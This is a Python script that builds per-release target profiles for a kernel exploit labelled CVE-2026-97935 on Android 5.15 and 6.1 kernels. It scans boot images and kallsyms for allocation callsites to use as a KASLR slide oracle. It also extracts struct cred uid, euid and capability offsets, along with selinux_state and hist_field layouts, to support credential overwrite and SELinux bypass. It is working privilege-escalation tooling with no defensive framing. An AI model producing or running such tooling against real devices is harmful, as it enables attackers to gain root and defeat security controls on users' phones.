#!/usr/bin/env python3
"""Offline EK-97935 calibration: raw Image + kallsyms -> one exact-release profile.

Only static inputs are used. The 5.15 cc1-inlined cred allocation has no stable
call_site inside prepare_creds, so its leak.cred_site_low21 is 0 (wildcard) and
the request size is tightened to sizeof(struct cred) (176 bytes). The engine
still verifies uid/euid and SELinux enforcing before handing off to finalize.
"""
import argparse, pathlib, re, struct, sys
from importlib.machinery import SourceFileLoader

ROOT = pathlib.Path(__file__).resolve().parent.parent
BTF = SourceFileLoader("cal98260", str(ROOT / "tools" / "calibrate-98260.py")).load_module()

def parse_kallsyms(path):
    sy = {}
    for l in path.read_text(errors="ignore").splitlines():
        s = l.split()
        if len(s) >= 3 and len(s[0]) == 16 and all(c in "0123456789abcdefABCDEF" for c in s[0]):
            sy[s[2]] = int(s[0], 16)
    return sy

def token_of(release):
    if release == "6.1.157-android14-11-maybe-dirty":
        return "3cb4124251e1"  # official boot and full-syms build of this dirty tree
    m = re.search(r"-g([0-9a-f]{12})", release)
    if not m:
        raise ValueError("no 12-hex git token in " + release)
    return m.group(1)

def scan_first_bl(image, sy, fn_name, allowed, span=0x60):
    fn = sy[fn_name]
    allowed_addrs = {sy[n] for n in allowed if n in sy}
    base = sy["_text"]
    for off in range(0, span, 4):
        w = struct.unpack_from("<I", image, fn - base + off)[0]
        if (w & 0xfc000000) != 0x94000000:
            continue
        imm = w & 0x3ffffff
        if imm & 0x2000000:
            imm -= 0x4000000
        target = fn + off + imm * 4
        if target in allowed_addrs:
            name = next(n for n, a in sy.items() if a == target and n in allowed)
            return off + 4, name
    return None, None

def btf_struct(rec, name):
    t = next(x for x in rec if x and x.get("kind") == 4 and x.get("name") == name)
    return t, {m[0]: m[2] // 8 for m in t["members"]}

def derive(release, image_path, syms_path, base):
    im = image_path.read_bytes()
    sy = parse_kallsyms(syms_path)
    rec = BTF.find_btf(im)
    if not rec:
        raise ValueError("BTF not found")
    for n in ("hid_allocate_device", "prepare_creds", "named_triggers", "selinux_state",
              "module_notify_list", "capable", "module_sect_read", "_text"):
        if n not in sy:
            raise ValueError("missing kallsyms symbol " + n)
    tok = token_of(release)
    # The HID allocation callsite gives a slide oracle; the cred callsite identifies cred.
    hid_ret, hid_fn = scan_first_bl(im, sy, "hid_allocate_device",
        {"kmem_cache_alloc_trace", "kmalloc_trace", "__kmalloc_cache_noprof"})
    if hid_ret is None:
        raise ValueError("HID allocation callsite not found")
    cred_ret, cred_fn = scan_first_bl(im, sy, "prepare_creds",
        {"kmem_cache_alloc", "kmem_cache_alloc_trace", "kmem_cache_alloc_noprof"})
    wildcard = cred_ret is None
    _hf, hf = btf_struct(rec, "hist_field")
    _cred, cred = btf_struct(rec, "cred")
    _uhid, uhid = btf_struct(rec, "uhid_device")
    _hid, hid = btf_struct(rec, "hid_device")
    _htd, htd = btf_struct(rec, "hist_trigger_data")
    pointer_fn = "fn_num" not in hf
    if pointer_fn:
        if "fn" not in hf:
            raise ValueError("hist_field has neither fn_num nor fn")
        if "hist_field_const.cfi_jt" in sy:
            const_fn = sy["hist_field_const.cfi_jt"]
        elif "hist_field_const" in sy:
            const_fn = sy["hist_field_const"]
        else:
            raise ValueError("missing hist_field_const")
        fn_num = 0
        fn_const = 0
    else:
        fn_num = hf["fn_num"]
        const_fn = 0
        fn_const = 3
    old = base
    upd = {
        "profile.name": "ek97935_" + tok,
        "profile.kernel_release": release,
        "profile.build": "static-boot-calibration",
        "symbol.hid_alloc_site": hex(sy["hid_allocate_device"] + hid_ret),
        "symbol.named_triggers": hex(sy["named_triggers"]),
        "symbol.selinux_state": hex(sy["selinux_state"]),
        "symbol.module_notify_list": hex(sy["module_notify_list"]),
        "symbol.hist_field_const": hex(const_fn),
        "leak.uhid_device_req": hex(_uhid["size"]),
        "leak.hid_device_req": hex(_hid["size"]),
        "leak.cred_site_low21": hex(0 if wildcard else ((sy["prepare_creds"] - sy["_text"] + cred_ret) & 0x1fffff)),
        "layout.h.size": hex(_htd["size"]),
        "layout.hf.fn_ptr": hex(hf.get("fn", 0x10)),
        "layout.hf.fn_num": hex(fn_num),
        "layout.hf.size": hex(hf["size"]),
        "layout.hf.offset": hex(hf["offset"]),
        "layout.hf.is_signed": hex(hf["is_signed"]),
        "layout.hf.var_name": hex(hf["var"]),
        "layout.hf.constant": hex(hf["constant"]),
        "value.hf.fn_const": str(fn_const),
        "value.hf.fn_is_pointer": "1" if pointer_fn else "0",
        "layout.cred.uid": hex(cred["uid"]),
        "layout.cred.suid": hex(cred["suid"]),
        "layout.cred.euid": hex(cred["euid"]),
        "layout.cred.fsuid": hex(cred["fsuid"]),
        "layout.cred.securebits": hex(cred["securebits"]),
        "layout.cred.cap_prm": hex(cred["cap_permitted"]),
        "layout.cred.cap_eff": hex(cred["cap_effective"]),
        "layout.cred.cap_bset": hex(cred["cap_bset"]),
    }
    if wildcard:
        # No fixed callsite in the image: only a cred-sized request is accepted.
        upd["leak.cred_req_min"] = hex(_cred["size"])
        upd["leak.cred_req_max"] = hex(_cred["size"])
    else:
        upd["leak.cred_req_min"] = old.get("leak.cred_req_min", "0x80")
        upd["leak.cred_req_max"] = old.get("leak.cred_req_max", "0x100")
    # Verify the other BTF-derived layouts against the common engine image layout.
    _, fef = btf_struct(rec, "ftrace_event_field")
    for k, m in (("name","name"),("type","type"),("filter_type","filter_type"),("offset","offset"),("size","size"),("is_signed","is_signed")):
        if old.get("layout.fef." + k) and int(old["layout.fef." + k], 0) != fef[m]:
            raise ValueError("ftrace_event_field layout drift: " + k)
    if hf["buckets"] != (0x28 if pointer_fn else 0x10):
        raise ValueError("hist_field buckets offset drift")
    if hf.get("fn", 0x10) != 0x10:
        raise ValueError("hist_field fn offset drift")
    if htd["n_fields"] != 0xb8 or htd["map"] != 0xf0:
        raise ValueError("hist_trigger_data layout drift")
    if wildcard and not pointer_fn:
        raise ValueError("cred site missing on non-5.15 layout")
    return tok, upd, dict(release=release, token=tok, hid_fn=hid_fn, hid_ret=hex(hid_ret),
                          cred_fn=cred_fn or "inlined/wildcard", cred_ret=hex(cred_ret) if cred_ret else "0",
                          ptr_fn=pointer_fn, const_fn=hex(const_fn), cred_size=_cred["size"],
                          uhid_size=_uhid["size"], hid_size=_hid["size"])

HEADER = [
    "# CVE-2026-97935 runtime profile (ExtractKit adaptation; static boot calibration).",
    "# Generated by tools/calibrate-97935.py from the raw boot Image and full kallsyms.",
    "# It has not been run on the matching device; unknown releases fail closed.",
    "# Manager/module/kallsyms-view settings belong to the shared finalizer, not this profile.",
    "#",
]

def render(base_text, updates):
    lines = base_text.splitlines()
    assert lines[0].startswith("# SPDX")
    i = 1
    while i < len(lines) and lines[i].startswith("#"):
        i += 1
    body = lines[i:]
    anchors = {
        "symbol.module_notify_list": "symbol.hist_field_const",
        "layout.hf.fn_num": "layout.hf.fn_ptr",
        "value.hf.fn_const": "value.hf.fn_is_pointer",
    }
    out = [lines[0]] + HEADER
    seen = set()
    keys = set()
    for l in body:
        s = l.strip()
        if s and not s.startswith("#") and "=" in s:
            k, v = s.split("=", 1)
            k = k.strip()
            if k in seen:
                raise ValueError("duplicate profile key " + k)
            seen.add(k)
            keys.add(k)
            out.append(k + "=" + updates[k] if k in updates else l)
            nk = anchors.get(k)
            if nk and nk not in updates:
                raise ValueError("missing update " + nk)
            if nk and nk not in seen and not any((x.strip().split("=",1)[0].strip()==nk) for x in body if x.strip() and not x.strip().startswith("#") and "=" in x):
                seen.add(nk)
                keys.add(nk)
                out.append(nk + "=" + updates[nk])
        else:
            out.append(l)
    missing = set(updates) - keys
    if missing:
        raise ValueError("updates missing from template: " + ",".join(sorted(missing)))
    return "\n".join(out) + "\n"

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--raw2", required=True, type=pathlib.Path)
    ap.add_argument("--kallsyms", required=True, type=pathlib.Path)
    ap.add_argument("--base-profile", required=True, type=pathlib.Path)
    ap.add_argument("--out-dir", required=True, type=pathlib.Path)
    ap.add_argument("--only", help="calibrate one token only (debug)")
    a = ap.parse_args()
    base_text = a.base_profile.read_text()
    base = {}
    for l in base_text.splitlines():
        if l.strip() and not l.lstrip().startswith("#") and "=" in l:
            k, v = l.split("=", 1)
            base[k.strip()] = v.strip()
    a.out_dir.mkdir(parents=True, exist_ok=True)
    images = sorted(a.raw2.glob("*.Image"))
    if len(images) != 30:
        raise SystemExit("expected 30 raw Images, found %d" % len(images))
    done = set()
    for ip in images:
        rel = ip.stem
        cand = [a.kallsyms / (rel + ".txt"), a.kallsyms / (rel + "--lz4.txt"), a.kallsyms / (rel + " (2).txt")]
        sp = next((p for p in cand if p.exists()), None)
        if sp is None:
            raise SystemExit("kallsyms missing for " + rel)
        tok, upd, info = derive(rel, ip, sp, base)
        if a.only and tok != a.only:
            continue
        if tok in done:
            raise SystemExit("duplicate token " + tok)
        done.add(tok)
        out = a.out_dir / ("ek97935-g" + tok + ".profile")
        out.write_text(render(base_text, upd))
        print(rel, "->", out.name, info)
    print("calibrated:", len(done), "profiles")

if __name__ == "__main__":
    main()